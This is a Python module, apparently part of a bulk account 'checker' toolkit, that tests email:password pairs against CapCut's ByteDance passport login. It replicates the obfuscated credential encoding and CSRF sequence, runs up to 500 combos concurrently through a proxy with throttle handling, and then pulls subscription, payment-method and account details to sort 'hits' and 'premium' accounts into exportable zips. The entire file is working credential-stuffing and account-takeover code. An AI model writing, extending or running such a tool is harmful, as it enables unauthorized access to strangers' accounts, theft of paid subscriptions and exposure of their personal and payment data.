"""CapCut checker (requests-only, no browser).

ByteDance passport + commerce, proven live 2026-12-15:
  - POST www.capcut.com/passport/web/user/check_email_registered
    (aid=348188, mix_mode XOR-5 hex email) issues the
    passport_csrf_token cookie.
  - POST www.capcut.com/passport/web/email/login/ with
    x-tt-passport-csrf-token + mix_mode email/password.
    Dummy -> error_code 1011 "Account doesn't exist" (real
    verdict, no captcha). Live account -> user_id, screen_name,
    user_create_time, session cookies.
  - GET passport/web/account/info/?aid=348188 then
    passport/web/account/info/ (sequence matters) -> account
    detail (username, connects, create_time, biz_target_idc).
  - POST commerce-us-ttp2.us.capcut.com/commerce/v3/trade/
    subscription_infos {"scene":["vip"],"vip_levels":["vip"],
    "app_id":348188} with session cookies -> ret 0,
    data.subscription_user_infos.vip.{subscription_infos,
    vip_infos}. (commerce-api-sg returns login error for web
    sessions; the US commerce host accepts them.) Empty lists
    = Free proven. Premium fields parsed defensively from the
    known shape: is_vip, vip_end_time, display_subscription_info,
    amount, currency_code, payment_method + generic deep fields.
Premium = active Pro/Team/Ultra/VIP subscription (is_vip or a
subscription with future vip_end_time). On-hold/expired kept
separate by classify.py. Credentials direct/CHECKER_PROXY
only, never free pool. Passwords/tokens never printed.
"""
from __future__ import annotations

import hashlib
import json
import re
import time

import streamcheck as sc

SERVICE = "CapCut"
EMOJI = "✂️"
CMD = "capcut"
TV_CMD = "capcut"
BULK_CAP = 500
BULK_CONCURRENCY = 10  # rocket 2026-12-15, adaptive gate slows on throttle
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.capcut.com"
PASSPORT = BASE + "/passport/web"
_Q = ("?aid=348188&account_sdk_source=web"
      "&sdk_version=2.1.10-tiktok&language=en")
COMMERCE = ("https://commerce-us-ttp2.us.capcut.com"
            "/commerce/v3/trade/subscription_infos")
SESSION_COOKIE_NAMES = ()

parse_capcut_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_capcut_cookies(data, filename=""):
    return []


def extract_capcut_code(text):
    return None


def _mix(value):
    return "".join("%02x" % (ord(c) ^ 5) for c in str(value))


def _session():
    return sc.make_session(BASE, BASE + "/login")


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


_SENSITIVE = {"token", "accesstoken", "refreshtoken", "password",
              "session_key", "sessionid", "sec_user_id", "email",
              "mobile", "birthday", "sign"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:80]
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if not isinstance(body, dict):
            continue
        for path, value in _flatten(body).items():
            if path not in extra:
                extra[path] = value
    return dict(list(extra.items())[:60])


def _deep(obj, keys):
    return sc.deep(obj, keys)


def build_capture(email, login_data, account_data, sub_data,
                  country=None, live_check=""):
    login_data = login_data or {}
    account_data = account_data or {}
    sub_data = sub_data or {}
    infos = ((sub_data.get("subscription_user_infos") or {})
             .get("vip") or {})
    subs = [x for x in (infos.get("subscription_infos") or [])
            if isinstance(x, dict)]
    vips = [x for x in (infos.get("vip_infos") or [])
            if isinstance(x, dict)]
    sub = subs[0] if subs else (vips[0] if vips else {})
    is_vip = _deep(sub_data, ("is_vip", "isVip", "vip"))
    if isinstance(is_vip, dict):
        is_vip = None
    end_raw = _deep(sub_data, ("vip_end_time", "end_time",
                               "expire_time", "expiry_time",
                               "valid_until", "next_renew_time"))
    expiry = sc.fmt_date(end_raw)
    days = sc.days_left(expiry)
    status_text = str(_deep(sub_data, (
        "subscription_status", "status", "state")) or "")
    display = _deep(sub_data, ("display_subscription_info",
                               "display_name", "plan_name",
                               "product_name", "level_name"))
    has_sub = bool(subs or vips)
    premium = bool(is_vip) or (has_sub and
                               (days is None or days >= 0))
    if has_sub and days is not None and days < 0:
        premium = False
    on_hold = any(w in status_text.lower() for w in
                  ("hold", "pause", "grace", "past_due",
                   "payment_failed", "suspended")) or None
    if on_hold:
        premium = False
    expired = bool(has_sub and days is not None and days < 0)
    if premium:
        plan = str(display or "CapCut Pro")
        if "capcut" not in plan.lower():
            plan = "CapCut " + plan
    elif expired:
        plan = str(display or "CapCut Pro (expired)")
    elif login_data:
        plan = "Free / no subscription"
    else:
        plan = None
    amount = _deep(sub_data, ("amount", "price", "paid_amount"))
    currency = _deep(sub_data, ("currency_code", "currency"))
    payment = _deep(sub_data, ("payment_method", "pay_method",
                               "payment_type", "channel"))
    auto_renew = _deep(sub_data, ("auto_renew", "is_auto_renew",
                                  "renew_status", "auto_renewal"))
    trial = _deep(sub_data, ("is_trial", "trial", "trial_status"))
    credits = _deep(sub_data, ("credits", "credit_amount",
                               "user_credit", "credit_balance"))
    if isinstance(credits, dict):
        credits = credits.get("amount")
    storage = _deep(sub_data, ("cloud_storage", "storage",
                               "space", "cloud_space"))
    if isinstance(storage, dict):
        storage = storage.get("total") or storage.get("amount")
    create_time = (account_data.get("create_time") or
                   login_data.get("user_create_time"))
    connects = account_data.get("connects") or \
        login_data.get("connects") or []
    cap = {
        "membership": ("Premium" if premium else
                       "On-Hold" if on_hold else
                       "Expired" if expired else
                       "Free" if login_data else None),
        "plan": plan,
        "subscription_status": (
            "On Hold" if on_hold else
            "Expired" if expired else
            status_text or ("Active" if premium else
                            "No subscription" if login_data
                            else None)),
        "is_premium": premium if login_data else None,
        "plan_active": bool(premium) if login_data else None,
        "is_vip": bool(is_vip) if is_vip is not None else None,
        "subscriptions_count": len(subs) + len(vips)
            if login_data else None,
        "display_subscription": sc.scalar(display),
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": days,
        "auto_renew": auto_renew if isinstance(
            auto_renew, bool) else sc.scalar(auto_renew),
        "on_hold": on_hold,
        "trial": trial if isinstance(trial, bool)
            else sc.scalar(trial),
        "price": sc.scalar(amount),
        "currency": sc.scalar(currency),
        "payment_method": sc.scalar(payment),
        "credits": sc.scalar(credits),
        "cloud_storage": sc.scalar(storage),
        "username": sc.scalar(account_data.get("username") or
                              login_data.get("name")),
        "screen_name": sc.scalar(
            account_data.get("screen_name") or
            login_data.get("screen_name")),
        "email_masked": sc.mask_email(email),
        "email_collected": login_data.get("email_collected"),
        "phone_collected": login_data.get("phone_collected"),
        "user_verified": login_data.get("user_verified"),
        "country": sc.scalar(country),
        "member_since": sc.fmt_date(create_time),
        "new_user": login_data.get("new_user"),
        "is_blocked": login_data.get("is_blocked"),
        "connects_count": len(connects) if connects else None,
        "biz_target_idc": sc.scalar(
            account_data.get("biz_target_idc")),
        "account_id": sc.scalar(
            account_data.get("user_id_str") or
            login_data.get("user_id_str")),
        "extra_fields": _extra_fields(
            {"login": login_data, "account": account_data,
             "subscription": sub_data}),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap


def check_capcut_account(email, password, session=None):
    s = session or _session()
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        sc.request(s, "post",
                   PASSPORT + "/user/check_email_registered" + _Q,
                   headers=form, timeout=20,
                   data={"mix_mode": "1", "email": _mix(email),
                         "fixed_mix_mode": "1"})
        csrf = dict(s.cookies.items()).get(
            "passport_csrf_token", "")
        resp = sc.request(
            s, "post", PASSPORT + "/email/login/" + _Q,
            headers=dict(form,
                         **{"x-tt-passport-csrf-token": csrf}),
            timeout=25,
            data={"mix_mode": "1", "email": _mix(email),
                  "password": _mix(password),
                  "fixed_mix_mode": "1"})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "CapCut login %s — password NOT proven "
                     "wrong." % type(exc).__name__, email)
    body = sc.resp_json(resp)
    data = body.get("data") or {}
    if body.get("message") != "success" or not data.get("user_id"):
        desc = str(data.get("description") or "")
        if data.get("captcha"):
            return _fail("captcha",
                         "CapCut asked for a captcha — "
                         "password NOT proven wrong.", email)
        if data.get("error_code") == 1011 or \
                "doesn't exist" in desc.lower():
            return _fail("wrong_password",
                         "CapCut account doesn't exist.", email)
        if "password" in desc.lower() or \
                "match our records" in desc.lower():
            return _fail("wrong_password",
                         "CapCut username/password doesn't "
                         "match.", email)
        classified = sc.classify_error(
            SERVICE, resp.status_code,
            (resp.text or "") + " " + desc)
        if classified:
            return _fail(classified[0], classified[1], email)
        return _fail("login_rejected",
                     "CapCut login HTTP %s %s — not proven "
                     "wrong password."
                     % (resp.status_code,
                        data.get("error_code")), email)
    notes = "login ok"
    account_data = {}
    try:
        sc.request(s, "get",
                   PASSPORT + "/account/info/?aid=348188",
                   timeout=20)
        r2 = sc.request(s, "get", PASSPORT + "/account/info/",
                        timeout=20)
        d2 = (sc.resp_json(r2).get("data") or {})
        if d2.get("user_id"):
            account_data = d2
            notes += "; account/info ok"
    except Exception as exc:
        notes += "; account/info %s" % type(exc).__name__
    sub_data = {}
    try:
        payload = {"scene": ["vip"], "vip_levels": ["vip"],
                   "app_id": 348188}
        body_str = json.dumps(payload, separators=(",", ":"))
        cookie_hdr = "; ".join(
            "%s=%s" % kv for kv in s.cookies.items())
        r3 = sc.request(
            s, "post", COMMERCE, timeout=20, data=body_str,
            headers={
                "Content-Type": "application/json",
                "sign-ver": "1",
                "sign": hashlib.md5(
                    body_str.encode()).hexdigest(),
                "appvr": "12.4.0", "app-sdk-version": "48.0.0",
                "appid": "348188",
                "device-time": str(int(time.time())),
                "tdid": "", "Cookie": cookie_hdr,
                "Origin": BASE, "Referer": BASE + "/"})
        b3 = sc.resp_json(r3)
        if str(b3.get("ret")) == "0":
            sub_data = b3.get("data") or {}
            notes += "; subscription_infos ok"
        else:
            notes += "; subscription_infos %s" % b3.get("errmsg")
    except Exception as exc:
        notes += "; subscription %s" % type(exc).__name__
    country = dict(s.cookies.items()).get("store-country-code")
    if country:
        country = country.upper()
    cap = build_capture(email, data, account_data, sub_data,
                        country=country, live_check=notes)
    cap["login_route"] = "ByteDance passport mail:pass"
    return {"alive": True, "verdict": "alive",
            "detail": "CapCut login ok.", "email": email,
            "capture": cap, "token": None}


def check_capcut_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "CapCut cookie files not supported — "
                 "send mail:pass.")


def try_capcut_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "CapCut has no TV login.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Is VIP", "is_vip"),
    ("Subscriptions", "subscriptions_count"),
    ("Display subscription", "display_subscription"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Credits", "credits"), ("Cloud storage", "cloud_storage"),
    ("Username", "username"), ("Screen name", "screen_name"),
    ("Email", "email_masked"),
    ("Email collected", "email_collected"),
    ("Phone collected", "phone_collected"),
    ("User verified", "user_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("New user", "new_user"), ("Blocked", "is_blocked"),
    ("Connected accounts", "connects_count"),
    ("Region IDC", "biz_target_idc"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"display_subscription", "expiry",
            "next_payment_date", "days_left", "auto_renew",
            "on_hold", "trial", "price", "currency",
            "payment_method", "credits", "cloud_storage"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "is_vip",
      "subscriptions_count", "display_subscription",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "trial", "price", "currency",
      "credits", "cloud_storage")),
    ("Payment", "card", "💳", ("payment_method",)),
    ("Account", "user", "👤",
     ("username", "screen_name", "email_masked",
      "email_collected", "phone_collected", "user_verified",
      "country", "member_since", "new_user", "is_blocked",
      "connects_count", "biz_target_idc", "extra_fields",
      "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_capcut_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_capcut_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_capcut_progress(done, total, hits=0, premium=0,
                           free=0, failed=0, stage="checking",
                           skipped=0, elapsed_s=None,
                           last_hits=None, bad=None, errors=None,
                           on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_capcut_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
